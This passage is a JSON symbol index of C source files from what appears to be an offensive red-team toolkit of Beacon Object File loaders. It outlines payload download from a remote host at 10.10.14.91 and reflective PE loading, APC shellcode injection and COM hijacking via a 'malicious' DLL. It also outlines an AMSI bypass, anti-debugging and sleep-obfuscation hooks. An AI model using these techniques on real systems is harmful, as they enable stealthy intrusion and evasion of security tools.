================================", "kind": "function", "line": 92, "name": "my_stricmp", "signature": "static int my_stricmp(const char *s1, const char *s2)"}, {"kind": "function", "line": 104, "name": "my_memcpy", "signature": "static void* my_memcpy(void* dst, const void* src, size_t len)"}, {"kind": "function", "line": 111, "name": "my_strcpy", "signature": "static void my_strcpy(char* dst, const char* src)"}, {"kind": "function", "line": 117, "name": "my_atoi", "signature": "static int my_atoi(const char* str)"}, {"kind": "function", "line": 126, "name": "ParseArgs", "signature": "static void ParseArgs(const char* args, int alen,\n                      char* host, int* port, ch..."}, {"doc": "================================ HOOKS ================================", "kind": "function", "line": 171, "name": "hookGetCommandLineW", "signature": "LPWSTR hookGetCommandLineW()"}, {"kind": "function", "line": 172, "name": "hookGetCommandLineA", "signature": "LPSTR hookGetCommandLineA()"}, {"kind": "function", "line": 173, "name": "hook__p___argv", "signature": "char*** __cdecl hook__p___argv(void)"}, {"kind": "function", "line": 174, "name": "hook__p___wargv", "signature": "wchar_t*** __cdecl hook__p___wargv(void)"}, {"kind": "function", "line": 175, "name": "hook__p___argc", "signature": "int* __cdecl hook__p___argc(void)"}, {"kind": "function", "line": 176, "name": "hook__wgetmainargs", "signature": "int hook__wgetmainargs(int* _Argc, wchar_t*** _Argv, wchar_t*** _Env, int _useless_, void* _useless)"}, {"kind": "function", "line": 182, "name": "hook__getmainargs", "signature": "int hook__getmainargs(int* _Argc, char*** _Argv, char*** _Env, int _useless_, void* _useless)"}, {"kind": "function", "line": 188, "name": "hookexit", "signature": "int __cdecl hookexit(int status)"}, {"kind": "function", "line": 199, "name": "hookExitProcess", "signature": "void __stdcall hookExitProcess(UINT statuscode)"}, {"doc": "================================ MASCARADA ================================", "kind": "function", "line": 207, "name": "masqueradeCmdline", "signature": "void masqueradeCmdline()"}, {"doc": "================================ PE UTILS (SIN CAMBIOS NECESARIOS) ================================", "kind": "function", "line": 304, "name": "GetNTHeaders", "signature": "char* GetNTHeaders(char* pe_buffer)"}, {"kind": "function", "line": 315, "name": "GetPEDirectory", "signature": "IMAGE_DATA_DIRECTORY* GetPEDirectory(PVOID pe_buffer, size_t dir_id)"}, {"kind": "function", "line": 325, "name": "RepairIAT", "signature": "BOOL RepairIAT(PVOID modulePtr)"}, {"kind": "function", "line": 383, "name": "my_stricmp", "signature": "my_stricmp(func_name, \"exit\") == 0 ||\n                    my_stricmp(func_name, \"_Exit\") == 0 ||\n..."}, {"kind": "function", "line": 403, "name": "RunPE", "signature": "DWORD WINAPI RunPE(LPVOID lpParameter)"}, {"kind": "function", "line": 409, "name": "PELoader", "signature": "void PELoader(char* data, DWORD datasize)"}, {"doc": "================================ DESCARGA ================================", "kind": "function", "line": 508, "name": "GetData", "signature": "DATA GetData(wchar_t* whost, DWORD port, wchar_t* wresource,\n             LPVOID (WINAPI *pVirtua..."}, {"doc": "================================ AES DECRYPT ================================", "kind": "function", "line": 701, "name": "DecryptAES", "signature": "void DecryptAES(char* shellcode, DWORD shellcodeLen, char* key, DWORD keyLen)"}, {"doc": "================================ FUNCIÓN PRINCIPAL BOF ================================", "kind": "function", "line": 770, "name": "go", "signature": "void go(char *args, int alen)"}, {"kind": "function", "line": 134, "name": "BeaconPrintf", "signature": "BeaconPrintf(CALLBACK_OUTPUT, \"[ParseArgs] raw=%s\\n\", buf);"}, {"kind": "function", "line": 194, "name": "void", "signature": "typedef void (WINAPI *pExitThread)(DWORD);"}, {"kind": "function", "line": 213, "name": "int", "signature": "typedef int (WINAPI *pMultiByteToWideChar)(UINT, DWORD, LPCSTR, int, LPWSTR, int);"}, {"kind": "function", "line": 215, "name": "HLOCAL", "signature": "typedef HLOCAL (WINAPI *pLocalAlloc)(UINT, SIZE_T);"}, {"doc": "Resolver VirtualAlloc/Free", "kind": "function", "line": 227, "name": "LPVOID", "signature": "typedef LPVOID (WINAPI *pVirtualAlloc)(LPVOID, SIZE_T, DWORD, DWORD);"}, {"kind": "function", "line": 228, "name": "BOOL", "signature": "typedef BOOL (WINAPI *pVirtualFree)(LPVOID, SIZE_T, DWORD);"}, {"kind": "function", "line": 240, "name": "pVirtualFree_fn", "signature": "pVirtualFree_fn(sz_masqCmd_Widh, 0, MEM_RELEASE);"}, {"kind": "function", "line": 269, "name": "pLocalFree_fn", "signature": "pLocalFree_fn(poi_masqArgvW);"}, {"kind": "function", "line": 406, "name": "entryPoint", "signature": "entryPoint();"}, {"kind": "function", "line": 429, "name": "NTSTATUS", "signature": "typedef NTSTATUS (NTAPI *NtUnmapViewOfSection_t)(HANDLE, PVOID);"}, {"kind": "function", "line": 432, "name": "NtUnmapViewOfSection", "signature": "NtUnmapViewOfSection(NtCurrentProcess(), preferAddr);"}, {"kind": "function", "line": 439, "name": "HANDLE", "signature": "typedef HANDLE (WINAPI *pCreateThread)(LPSECURITY_ATTRIBUTES, SIZE_T, LPTHREAD_START_ROUTINE, LPVOID, DWORD, LPDWORD);"}, {"kind": "function", "line": 440, "name": "DWORD", "signature": "typedef DWORD (WINAPI *pWaitForSingleObject)(HANDLE, DWORD);"}, {"kind": "function", "line": 496, "name": "pWaitForSingleObject_fn", "signature": "pWaitForSingleObject_fn(hThread, INFINITE);"}, {"kind": "function", "line": 497, "name": "pCloseHandle_fn", "signature": "pCloseHandle_fn(hThread);"}, {"kind": "function", "line": 501, "name": "ep", "signature": "ep();"}, {"doc": "Resolver todas las funciones", "kind": "function", "line": 534, "name": "HINTERNET", "signature": "typedef HINTERNET (WINAPI *pWinHttpOpen)(LPCWSTR, DWORD, LPCWSTR, LPCWSTR, DWORD);"}, {"kind": "function", "line": 591, "name": "pWinHttpCloseHandle_fn", "signature": "pWinHttpCloseHandle_fn(hSession);"}, {"kind": "function", "line": 691, "name": "pFreeLibrary_fn", "signature": "pFreeLibrary_fn(hWinHttp);"}, {"doc": "You should have received a copy of the icense along with Black Basalt Beacon BOF LazyLoader.  If not, see <https://lazyown.ct.ws/>. Copyright (c) LazyOwn RedTeam 2025. All rights reserved.  define WIN32_LEAN_AND_MEAN include <windows.h> include \"beacon.h\" ================================= Ejemplo de uso: bof:http://10.10.14.91/loader.x64.o 10.10.14.91:80 cipher.bin key.bin ================================= ================================ IMPORTS DIRECTOS ================================", "kind": "variable", "line": 29, "name": "__imp_LoadLibraryA", "signature": "extern PVOID __imp_LoadLibraryA;"}, {"kind": "variable", "line": 30, "name": "__imp_GetProcAddress", "signature": "extern PVOID __imp_GetProcAddress;"}, {"kind": "macro", "line": 20, "name": "WIN32_LEAN_AND_MEAN", "signature": "#define WIN32_LEAN_AND_MEAN"}, {"kind": "macro", "line": 47, "name": "NT_SUCCESS", "signature": "#define NT_SUCCESS(Status)"}, {"kind": "macro", "line": 49, "name": "NtCurrentProcess", "signature": "#define NtCurrentProcess()"}, {"kind": "macro", "line": 64, "name": "PROV_RSA_AES", "signature": "#define PROV_RSA_AES"}, {"kind": "macro", "line": 66, "name": "CRYPT_VERIFYCONTEXT", "signature": "#define CRYPT_VERIFYCONTEXT"}, {"kind": "macro", "line": 67, "name": "CALG_SHA_256", "signature": "#define CALG_SHA_256"}, {"kind": "macro", "line": 68, "name": "CALG_AES_256", "signature": "#define CALG_AES_256"}, {"kind": "macro", "line": 69, "name": "WINHTTP_ACCESS_TYPE_DEFAULT_PROXY", "signature": "#define WINHTTP_ACCESS_TYPE_DEFAULT_PROXY"}, {"kind": "macro", "line": 71, "name": "WINHTTP_NO_PROXY_NAME", "signature": "#define WINHTTP_NO_PROXY_NAME"}, {"kind": "macro", "line": 72, "name": "WINHTTP_NO_PROXY_BYPASS", "signature": "#define WINHTTP_NO_PROXY_BYPASS"}, {"kind": "macro", "line": 73, "name": "WINHTTP_NO_REFERER", "signature": "#define WINHTTP_NO_REFERER"}, {"kind": "macro", "line": 74, "name": "WINHTTP_DEFAULT_ACCEPT_TYPES", "signature": "#define WINHTTP_DEFAULT_ACCEPT_TYPES"}, {"kind": "macro", "line": 75, "name": "WINHTTP_NO_ADDITIONAL_HEADERS", "signature": "#define WINHTTP_NO_ADDITIONAL_HEADERS"}, {"kind": "macro", "line": 76, "name": "WINHTTP_NO_REQUEST_DATA", "signature": "#define WINHTTP_NO_REQUEST_DATA"}]}, {"id": "loader2.c", "kind": "module", "label": "loader2.c", "language": "c", "sha256": "099240cec606a4c1", "symbol_count": 35, "symbols": [{"doc": "=============== SAFE MEMORY VALIDATION ===============", "kind": "function", "line": 93, "name": "IsMemoryReadableSafe", "signature": "static BOOLEAN IsMemoryReadableSafe(LPVOID ptr, SIZE_T size)"}, {"doc": "=============== CORRECTED APC-BASED INJECTION (NOT TRULY THREADLESS) ===============", "kind": "function", "line": 128, "name": "CorrectedAPCBasedInjection", "signature": "static BOOLEAN CorrectedAPCBasedInjection(DWORD target_pid, LPVOID shellcode, SIZE_T shellcode_size)"}, {"doc": "=============== FUNCTIONAL COM HIJACKING WITH TRIGGER ===============", "kind": "function", "line": 226, "name": "FunctionalCOMHijack", "signature": "static BOOLEAN FunctionalCOMHijack()"}, {"doc": "=============== ENHANCED VEH HANDLER WITH ANTI-DEBUGGING ===============", "kind": "function", "line": 319, "name": "EnhancedVectoredExceptionHandler", "signature": "static LONG WINAPI EnhancedVectoredExceptionHandler(PEXCEPTION_POINTERS ExceptionInfo)"}, {"doc": "=============== ENHANCED AMSI BYPASS ===============", "kind": "function", "line": 379, "name": "EnhancedAMSIBypass", "signature": "static BOOLEAN EnhancedAMSIBypass()"}, {"doc": "=============== ENHANCED MEMORY FLUCTUATION ===============", "kind": "function", "line": 421, "name": "EnhancedMemoryFluctuationWithAdvancedVEH", "signature": "static BOOLEAN EnhancedMemoryFluctuationWithAdvancedVEH()"}, {"doc": "=============== MAIN APPLICATION - FULLY CORRECTED ===============", "kind": "function", "line": 477, "name": "main", "signature": "int main(int argc, char* argv[])"}, {"doc": "LIMITATION ACKNOWLEDGMENT: This is NOT truly \"threadless\" APC injection requires target threads to be in alertable state Many modern processes do not reliably enter alertable state", "kind": "function", "line": 139, "name": "printf", "signature": "printf(\"[*] APC-based injection attempt for PID %d\\n\", target_pid);"}, {"kind": "function", "line": 147, "name": "fprintf", "signature": "fprintf(stderr, \"[!] Failed to open process PID %d (error: %lu)\\n\", target_pid, GetLastError());"}, {"kind": "function", "line": 154, "name": "CloseHandle", "signature": "CloseHandle(target_process);"}, {"kind": "function", "line": 195, "name": "VirtualFreeEx", "signature": "VirtualFreeEx(target_process, remote_shellcode, 0, MEM_RELEASE);"}, {"kind": "function", "line": 242, "name": "strcat", "signature": "strcat(dll_path, \"\\\\malicious_com_trigger.dll\");"}, {"doc": "Set description that sounds legitimate", "kind": "function", "line": 252, "name": "RegSetValueExA", "signature": "RegSetValueExA(clsid_key, NULL, 0, REG_SZ, (BYTE*)\"Microsoft Windows Media Player Plugin\", 35);"}, {"kind": "function", "line": 257, "name": "RegCloseKey", "signature": "RegCloseKey(clsid_key);"}, {"kind": "function", "line": 291, "name": "WriteFile", "signature": "WriteFile(trigger_file, trigger_msg, strlen(trigger_msg), &bytes_written, NULL);"}, {"kind": "function", "line": 307, "name": "strcpy", "signature": "strcpy(g_com_state->RegistryPath, REGISTRY_KEY_SOFTWARE_CLASSES \"CLSID\\\\\" MALICIOUS_CLSID);"}, {"kind": "function", "line": 365, "name": "ExitProcess", "signature": "ExitProcess(0xC0000025);"}, {"kind": "function", "line": 394, "name": "memcpy", "signature": "memcpy(g_enhanced_amsi_bytes, (BYTE*)amsi_scan_buffer, 16);"}, {"kind": "function", "line": 409, "name": "VirtualProtect", "signature": "VirtualProtect(amsi_scan_buffer, 16, old_protection, &old_protection);"}, {"kind": "function", "line": 410, "name": "FreeLibrary", "signature": "FreeLibrary(amsi_dll);"}, {"doc": "Cleanup on failure", "kind": "function", "line": 466, "name": "free", "signature": "free(xor_key);"}, {"kind": "function", "line": 467, "name": "VirtualFree", "signature": "VirtualFree(base_address, 0, MEM_RELEASE);"}, {"kind": "function", "line": 486, "name": "FreeConsole", "signature": "FreeConsole();"}, {"kind": "function", "line": 590, "name": "Sleep", "signature": "Sleep(3000);"}, {"kind": "function", "line": 598, "name": "RemoveVectoredExceptionHandler", "signature": "RemoveVectoredExceptionHandler(g_enhanced_veh_handler);"}, {"kind": "macro", "line": 25, "name": "APC_TARGET_DLL", "signature": "#define APC_TARGET_DLL"}, {"kind": "macro", "line": 26, "name": "REMOTE_THREADLESS_PORT", "signature": "#define REMOTE_THREADLESS_PORT"}, {"kind": "macro", "line": 27, "name": "TRIGGER_FILE", "signature": "#define TRIGGER_FILE"}, {"kind": "macro", "line": 30, "name": "MALICIOUS_CLSID", "signature": "#define MALICIOUS_CLSID"}, {"kind": "macro", "line": 31, "name": "MALICIOUS_INTERFACE_IID", "signature": "#define MALICIOUS_INTERFACE_IID"}, {"kind": "macro", "line": 32, "name": "REGISTRY_KEY_SOFTWARE_CLASSES", "signature": "#define REGISTRY_KEY_SOFTWARE_CLASSES"}, {"kind": "macro", "line": 33, "name": "TRIGGER_CLASS", "signature": "#define TRIGGER_CLASS"}, {"kind": "macro", "line": 36, "name": "VEH_EXCEPTION_CODE", "signature": "#define VEH_EXCEPTION_CODE"}, {"kind": "macro", "line": 37, "name": "VEH_NONCONTINUABLE", "signature": "#define VEH_NONCONTINUABLE"}, {"kind": "macro", "line": 38, "name": "VEH_SINGLE_STEP", "signature": "#define VEH_SINGLE_STEP"}]}, {"doc": "define WIN32_LEAN_AND_MEAN include <windows.h> include \"beacon.h\"  ================================ TIPOS DE WINDOWS FALTANTES (BOF) ================================", "id": "loader_fluc.c", "kind": "module", "label": "loader_fluc.c", "language": "c", "sha256": "4f4ac1f7be58a4e0", "symbol_count": 94, "symbols": [{"kind": "struct", "line": 36, "name": "_MODULEINFO"}, {"doc": "================================ TIPOS ================================", "kind": "struct", "line": 77, "name": "DATA"}, {"kind": "struct", "line": 78, "name": "SLEEP_HOOK"}, {"kind": "struct", "line": 79, "name": "FLUX_CTX"}, {"doc": "================================ TIPOS DE WINDOWS FALTANTES (BOF) ================================", "kind": "type_alias", "line": 8, "name": "HINTERNET", "signature": "typedef void* HINTERNET;"}, {"kind": "type_alias", "line": 9, "name": "HCRYPTPROV", "signature": "typedef void* HCRYPTPROV;"}, {"kind": "type_alias", "line": 10, "name": "HCRYPTHASH", "signature": "typedef void* HCRYPTHASH;"}, {"kind": "type_alias", "line": 11, "name": "HCRYPTKEY", "signature": "typedef void* HCRYPTKEY;"}, {"kind": "type_alias", "line": 12, "name": "NTSTATUS", "signature": "typedef ULONG NTSTATUS;"}, {"kind": "type_alias", "line": 13, "name": "ALG_ID", "signature": "typedef WORD ALG_ID;"}, {"kind": "type_alias", "line": 14, "name": "LPCWSTR", "signature": "typedef const wchar_t* LPCWSTR;"}, {"kind": "type_alias", "line": 15, "name": "LPWSTR", "signature": "typedef wchar_t* LPWSTR;"}, {"kind": "type_alias", "line": 16, "name": "LPCSTR", "signature": "typedef const char* LPCSTR;"}, {"kind": "type_alias", "line": 17, "name": "LPSTR", "signature": "typedef char* LPSTR;"}, {"kind": "type_alias", "line": 18, "name": "LONG", "signature": "typedef long LONG;"}, {"kind": "type_alias", "line": 19, "name": "DWORD", "signature": "typedef unsigned long DWORD;"}, {"kind": "type_alias", "line": 20, "name": "WORD", "signature": "typedef unsigned short WORD;"}, {"kind": "type_alias", "line": 21, "name": "LPVOID", "signature": "typedef void* LPVOID;"}, {"kind": "type_alias", "line": 22, "name": "HANDLE", "signature": "typedef void* HANDLE;"}, {"kind": "type_alias", "line": 23, "name": "BOOL", "signature": "typedef int BOOL;"}, {"kind": "type_alias", "line": 24, "name": "UINT", "signature": "typedef unsigned int UINT;"}, {"kind": "type_alias", "line": 25, "name": "DWORD_PTR", "signature": "typedef unsigned long long DWORD_PTR;"}, {"kind": "type_alias", "line": 26, "name": "LPDWORD", "signature": "typedef DWORD* LPDWORD;"}, {"kind": "type_alias", "line": 27, "name": "LPBYTE", "signature": "typedef BYTE* LPBYTE;"}, {"kind": "type_alias", "line": 28, "name": "LPCVOID", "signature": "typedef const void* LPCVOID;"}, {"kind": "type_alias", "line": 29, "name": "HINTERNET", "signature": "typedef void* HINTERNET;"}, {"kind": "type_alias", "line": 30, "name": "HCRYPTPROV", "signature": "typedef void* HCRYPTPROV;"}, {"kind": "type_alias", "line": 31, "name": "HCRYPTHASH", "signature": "typedef void* HCRYPTHASH;"}, {"kind": "type_alias", "line": 32, "name": "HCRYPTKEY", "signature": "typedef void* HCRYPTKEY;"}, {"kind": "type_alias", "line": 33, "name": "NTSTATUS", "signature": "typedef ULONG NTSTATUS;"}, {"kind": "type_alias", "line": 34, "name": "ALG_ID", "signature": "typedef WORD ALG_ID;"}, {"kind": "type_alias", "line": 35, "name": "LPDWORD_PTR", "signature": "typedef DWORD_PTR* LPDWORD_PTR;"}, {"kind": "type_alias", "line": 36, "name": "lpBaseOfDll", "signature": "typedef struct _MODULEINFO { LPVOID lpBaseOfDll;"}, {"doc": "================================ AUX CRT-FREE ================================", "kind": "function", "line": 92, "name": "my_memcpy", "signature": "static void* my_memcpy(void* d, const void* s, SIZE_T n)"}, {"kind": "function", "line": 93, "name": "my_stricmp", "signature": "static int my_stricmp(const char* a, const char* b)"}, {"doc": "================================ VEH ================================", "kind": "function", "line": 98, "name": "VEH", "signature": "static LONG CALLBACK VEH(PEXCEPTION_POINTERS p)"}, {"doc": "================================ TRAMPOLÍN + HOOK SLEEP ================================", "kind": "function", "line": 122, "name": "InstallHook", "signature": "static BOOL InstallHook(BYTE* target, LPVOID hook, BYTE* backup)"}, {"kind": "function", "line": 136, "name": "RemoveHook", "signature": "static void RemoveHook(BYTE* target, BYTE* backup)"}, {"kind": "function", "line": 143, "name": "HookedSleep", "signature": "static void WINAPI HookedSleep(DWORD ms)"}, {"doc": "================================ PE LOADER (YA LO TENÍAS) ================================", "kind": "function", "line": 173, "name": "GetNTHeaders", "signature": "char* GetNTHeaders(char* pe_buffer)"}, {"kind": "function", "line": 183, "name": "GetPEDirectory", "signature": "IMAGE_DATA_DIRECTORY* GetPEDirectory(PVOID pe_buffer, size_t dir_id)"}, {"kind": "function", "line": 192, "name": "RepairIAT", "signature": "BOOL RepairIAT(PVOID modulePtr)"}, {"kind": "function", "line": 242, "name": "RunPE", "signature": "DWORD WINAPI RunPE(LPVOID lpParameter)"}, {"kind": "function", "line": 248, "name": "PELoader", "signature": "void PELoader(char* data, DWORD datasize)"}, {"doc": "================================ AES DECRYPT (YA LO TENÍAS) ================================", "kind": "function", "line": 361, "name": "DecryptAES", "signature": "void DecryptAES(char* data, DWORD* dataLen, char* key, DWORD keyLen)"}, {"doc": "================================ DOWNLOAD (YA LO TENÍAS) ================================", "kind": "function", "line": 405, "name": "GetData", "signature": "DATA GetData(wchar_t* whost, DWORD port, wchar_t* wresource,\n             LPVOID (WINAPI *pVirtua..."}, {"doc": "================================ PARSER ARGS ================================", "kind": "function", "line": 494, "name": "ParseArgs", "signature": "static void ParseArgs(const char* args, int alen, char* host, int* port, char* pe, char* key, BOO..."}, {"doc": "================================ GO ================================", "kind": "function", "line": 523, "name": "go", "signature": "void go(char *args, int alen)"}, {"kind": "function", "line": 105, "name": "BeaconPrintf", "signature": "BeaconPrintf(CALLBACK_OUTPUT, \"[VEH] AV en .text – descifrando y restaurando RX\\n\");"}, {"kind": "function", "line": 129, "name": "LONG", "signature": "typedef LONG (NTAPI *pNtFlush)(HANDLE, PVOID, ULONG);"}, {"kind": "function", "line": 245, "name": "entryPoint", "signature": "entryPoint();"}, {"kind": "function", "line": 256, "name": "LPVOID", "signature": "typedef LPVOID (WINAPI *pVirtualAlloc_t)(LPVOID, SIZE_T, DWORD, DWORD);"}, {"kind": "function", "line": 257, "name": "BOOL", "signature": "typedef BOOL (WINAPI *pVirtualFree_t)(LPVOID, SIZE_T, DWORD);"}, {"kind": "function", "line": 258, "name": "HANDLE", "signature": "typedef HANDLE (WINAPI *pCreateThread_t)(LPSECURITY_ATTRIBUTES, SIZE_T, LPTHREAD_START_ROUTINE, LPVOID, DWORD, LPDWORD);"}, {"kind": "function", "line": 259, "name": "DWORD", "signature": "typedef DWORD (WINAPI *pWaitForSingleObject_t)(HANDLE, DWORD);"}, {"kind": "function", "line": 279, "name": "NTSTATUS", "signature": "typedef NTSTATUS (*NtUnmapViewOfSection_t)(HANDLE, PVOID);"}, {"kind": "function", "line": 300, "name": "pVirtualFree_fn", "signature": "pVirtualFree_fn(pImageBase, 0, MEM_RELEASE);"}, {"kind": "function", "line": 350, "name": "pWaitForSingleObject_fn", "signature": "pWaitForSingleObject_fn(hThread, INFINITE);"}, {"kind": "function", "line": 351, "name": "pCloseHandle_fn", "signature": "pCloseHandle_fn(hThread);"}, {"kind": "function", "line": 354, "name": "ep", "signature": "ep();"}, {"kind": "function", "line": 418, "name": "HINTERNET", "signature": "typedef HINTERNET (*pWinHttpOpen)(LPCWSTR, DWORD, LPCWSTR, LPCWSTR, DWORD);"}, {"kind": "function", "line": 477, "name": "pWinHttpCloseHandle_fn", "signature": "cleanup: pWinHttpCloseHandle_fn(hRequest);"}, {"kind": "function", "line": 540, "name": "int", "signature": "typedef int (WINAPI *pMultiByteToWideChar)(UINT, DWORD, LPCSTR, int, LPWSTR, int);"}, {"kind": "function", "line": 558, "name": "pMultiByteToWideChar_fn", "signature": "pMultiByteToWideChar_fn(CP_UTF8, 0, host, -1, whost, len);"}, {"doc": "================================ IMPORTS DIRECTOS (BOF) ================================", "kind": "variable", "line": 57, "name": "__imp_LoadLibraryA", "signature": "extern PVOID __imp_LoadLibraryA;"}, {"kind": "variable", "line": 58, "name": "__imp_GetProcAddress", "signature": "extern PVOID __imp_GetProcAddress;"}, {"kind": "variable", "line": 59, "name": "__imp_VirtualAlloc", "signature": "extern PVOID __imp_VirtualAlloc;"}, {"kind": "variable", "line": 60, "name": "__imp_VirtualFree", "signature": "extern PVOID __imp_VirtualFree;"}, {"kind": "variable", "line": 61, "name": "__imp_VirtualProtect", "signature": "extern PVOID __imp_VirtualProtect;"}, {"kind": "variable", "line": 62, "name": "__imp_Sleep", "signature": "extern PVOID __imp_Sleep;"}, {"kind": "variable", "line": 63, "name": "__imp_CreateThread", "signature": "extern PVOID __imp_CreateThread;"}, {"kind": "variable", "line": 64, "name": "__imp_WaitForSingleObject", "signature": "extern PVOID __imp_WaitForSingleObject;"}, {"kind": "variable", "line": 65, "name": "__imp_CloseHandle", "signature": "extern PVOID __imp_CloseHandle;"}, {"kind": "variable", "line": 66, "name": "__imp_MultiByteToWideChar", "signature": "extern PVOID __imp_MultiByteToWideChar;"}, {"kind": "variable", "line": 67, "name": "__imp_WideCharToMultiByte", "signature": "extern PVOID __imp_WideCharToMultiByte;"}, {"kind": "variable", "line": 68, "name": "__imp_LocalAlloc", "signature": "extern PVOID __imp_LocalAlloc;"}, {"kind": "variable", "line": 69, "name": "__imp_LocalFree", "signature": "extern PVOID __imp_LocalFree;"}, {"kind": "variable", "line": 70, "name": "__imp_RtlZeroMemory", "signature": "extern PVOID __imp_RtlZeroMemory;"}, {"kind": "variable", "line": 71, "name": "__imp_RtlCopyMemory", "signature": "extern PVOID __imp_RtlCopyMemory;"}, {"kind": "variable", "line": 72, "name": "__imp_GetCurrentProcess", "signature": "extern PVOID __imp_GetCurrentProcess;"}, {"kind": "macro", "line": 1, "name": "WIN32_LEAN_AND_MEAN", "signature": "#define WIN32_LEAN_AND_MEAN"}, {"kind": "macro", "line": 37, "name": "NT_SUCCESS", "signature": "#define NT_SUCCESS(Status)"}, {"kind": "macro", "line": 39, "name": "NtCurrentProcess", "signature": "#define NtCurrentProcess()"}, {"kind": "macro", "line": 40, "name": "PROV_RSA_AES", "signature": "#define PROV_RSA_AES"}, {"kind": "macro", "line": 42, "name": "CRYPT_VERIFYCONTEXT", "signature": "#define CRYPT_VERIFYCONTEXT"}, {"kind": "macro", "line": 43, "name": "CALG_SHA_256", "signature": "#define CALG_SHA_256"}, {"kind": "macro", "line": 44, "name": "CALG_AES_256", "signature": "#define CALG_AES_256"}, {"kind": "macro", "line": 45, "name": "WINHTTP_ACCESS_TYPE_DEFAULT_PROXY", "signature": "#define WINHTTP_ACCESS_TYPE_DEFAULT_PROXY"}, {"kind": "macro", "line": 47, "name": "WINHTTP_NO_PROXY_NAME", "signature": "#define WINHTTP_NO_PROXY_NAME"}, {"kind": "macro", "line": 48, "name": "WINHTTP_NO_PROXY_BYPASS", "signature": "#define WINHTTP_NO_PROXY_BYPASS"}, {"kind": "macro", "line": 49, "name": "WINHTTP_NO_REFERER", "signature": "#define WINHTTP_NO_REFERER"}, {"kind": "macro", "line": 50, "name": "WINHTTP_DEFAULT_ACCEPT_TYPES", "signature": "#define WINHTTP_DEFAULT_ACCEPT_TYPES"}, {"kind": "macro", "line": 51, "name": "WINHTTP_NO_ADDITIONAL_HEADERS", "signature": "#define WINHTTP_NO_ADDITIONAL_HEADERS"}, {"kind": "macro", "line": 52, "name": "WINHTTP_NO_REQUEST_DATA", "signature": "#define WINHTTP_NO_REQUEST_DATA"}]}, {"id": "shellcodeloader.c", "kind": "module", "label": "shellcodeloader.c", "language": "c", "sha256": "95dcc8e7ac07a437", "symbol_count": 47, "symbols": [{"kind": "struct", "line": 51, "name": "_CLIENT_ID"}, {"kind": "struct", "line": 56, "name": "_UNICODE_STRING"}, {"kind": "struct", "line": 62, "name": "_OBJECT_ATTRIBUTES"}, {"doc": "================================ ESTRUCTURAS DE PEB (para _GetModuleHandle) ================================", "kind": "struct", "line": 83, "name": "_PEB_LDR_DATA"}, {"kind": "struct", "line": 89, "name": "_LDR_MODULE"}, {"kind": "struct", "line": 105, "name": "_PEB"}, {"doc": "================================ DESCARGA (reutilizada de tu loader) ================================", "kind": "struct", "line": 255, "name": "DATA"}, {"doc": "================================ TIPOS NECESARIOS ================================", "kind": "type_alias", "line": 46, "name": "NTSTATUS", "signature": "typedef LONG NTSTATUS;"}, {"doc": "ifndef NT_SUCCESS define NT_SUCCESS(Status) ((NTSTATUS)(Status) >= 0) endif", "kind": "type_alias", "line": 50, "name": "UniqueProcess", "signature": "typedef struct _CLIENT_ID { PVOID UniqueProcess;"}, {"kind": "type_alias", "line": 55, "name": "Length", "signature": "typedef struct _UNICODE_STRING { USHORT Length;"}, {"kind": "type_alias", "line": 61, "name": "Length", "signature": "typedef struct _OBJECT_ATTRIBUTES { ULONG Length;"}, {"doc": "================================ ESTRUCTURAS DE PEB (para _GetModuleHandle) ================================", "kind": "type_alias", "line": 83, "name": "Reserved1", "signature": "typedef struct _PEB_LDR_DATA { BYTE Reserved1[8];"}, {"kind": "type_alias", "line": 88, "name": "InLoadOrderModuleList", "signature": "typedef struct _LDR_MODULE { LIST_ENTRY InLoadOrderModuleList;"}, {"kind": "type_alias", "line": 104, "name": "Reserved1", "signature": "typedef struct _PEB { BYTE Reserved1[2];"}, {"kind": "type_alias", "line": 259, "name": "HINTERNET", "signature": "typedef void* HINTERNET;"}, {"doc": "================================ FUNCIONES AUXILIARES ================================", "kind": "function", "line": 123, "name": "my_memcpy", "signature": "static void* my_memcpy(void* dst, const void* src, size_t len)"}, {"kind": "function", "line": 129, "name": "my_strlen", "signature": "static int my_strlen(const char* str)"}, {"kind": "function", "line": 135, "name": "my_atoi", "signature": "static int my_atoi(const char* str)"}, {"kind": "function", "line": 144, "name": "ParseArgs", "signature": "static void ParseArgs(const char* args, int alen,\n                      DWORD* pid, char* dll, ch..."}, {"doc": "================================ HASHING FNV-1a ================================", "kind": "function", "line": 185, "name": "HashStringFowlerNollVoVariant1aA", "signature": "ULONG HashStringFowlerNollVoVariant1aA(LPCSTR String)"}, {"kind": "function", "line": 193, "name": "HashStringFowlerNollVoVariant1aW", "signature": "ULONG HashStringFowlerNollVoVariant1aW(LPCWSTR String)"}, {"doc": "================================ RESOLUCIÓN MANUAL DE MÓDULOS Y FUNCIONES ================================", "kind": "function", "line": 206, "name": "_GetModuleHandle", "signature": "HMODULE _GetModuleHandle(ULONG dllHash)"}, {"kind": "function", "line": 222, "name": "_GetProcAddress", "signature": "FARPROC _GetProcAddress(HMODULE dllBase, ULONG funcHash)"}, {"doc": "define WINHTTP_ACCESS_TYPE_DEFAULT_PROXY 0 define WINHTTP_NO_PROXY_NAME NULL define WINHTTP_NO_PROXY_BYPASS NULL define WINHTTP_NO_REFERER NULL define WINHTTP_DEFAULT_ACCEPT_TYPES NULL define WINHTTP_NO_ADDITIONAL_HEADERS NULL define WINHTTP_NO_REQUEST_DATA NULL", "kind": "function", "line": 268, "name": "GetData", "signature": "DATA GetData(wchar_t* whost, DWORD port, wchar_t* wresource,\n             LPVOID (WINAPI *pVirtua..."}, {"doc": "================================ BÚSQUEDA DE MEMORY HOLE ================================", "kind": "function", "line": 392, "name": "findMemoryHole", "signature": "UINT_PTR findMemoryHole(HANDLE proc, UINT_PTR exportAddr, SIZE_T size)"}, {"doc": "================================ FUNCIÓN PRINCIPAL ================================", "kind": "function", "line": 419, "name": "go", "signature": "void go(char *args, int alen)"}, {"doc": "================================ TIPOS DE NTAPI ================================", "kind": "function", "line": 246, "name": "NTSTATUS", "signature": "typedef NTSTATUS (NTAPI* typeNtOpenProcess)(PHANDLE, ACCESS_MASK, POBJECT_ATTRIBUTES, PCLIENT_ID);"}, {"kind": "function", "line": 281, "name": "BeaconPrintf", "signature": "BeaconPrintf(CALLBACK_ERROR, \"[-] GetData: __imp_LoadLibraryA o __imp_GetProcAddress es NULL\\n\");"}, {"kind": "function", "line": 289, "name": "HINTERNET", "signature": "typedef HINTERNET (WINAPI *pWinHttpOpen)(LPCWSTR, DWORD, LPCWSTR, LPCWSTR, DWORD);"}, {"kind": "function", "line": 293, "name": "BOOL", "signature": "typedef BOOL (WINAPI *pWinHttpSendRequest)(HINTERNET, LPCWSTR, DWORD, LPVOID, 